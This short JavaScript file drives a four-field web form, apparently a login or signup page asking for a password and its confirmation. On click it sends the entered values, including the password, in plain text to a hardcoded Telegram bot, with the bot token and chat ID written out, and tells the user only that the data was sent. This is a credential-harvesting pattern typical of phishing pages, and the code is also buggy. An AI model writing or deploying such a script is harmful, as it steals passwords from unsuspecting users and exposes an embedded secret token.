const text1 = document.querySelector('#text1')
const text2 = document.querySelector('#text2')
const text3 = document.querySelector('#text3')
const text4 = document.querySelector('#text4')
const btn = document.querySelector('#btn')

async function sendMessage(event) {
    event.preventDefault();

    let texts = text1.value + "\n " + text2.value + " \n" + text3.value + " \n" + text4.value
    text1.value = ''
    text2.value = ''
    text3.value = ''
    text4.value = ''

    let token = "8087924559:AAF_gSAnv-NVXO87sfd_YENf4-0XC0ciOck";
    let chatId = 7756012809;

    let ApiUrl = `https://api.telegram.org/bot${token}/sendMessage?chat_id=${chatId}&text=${texts}`;

    await fetch(ApiUrl)
        .then(res => res.json())
        .then(res => alert("malumot jonatildi"))
}

btn.addEventListener('click', ()=>{
    sendMessage()
    if(text3.value !== text4.value){
        alert('confirm parolni boshqattang tering')
    }
})



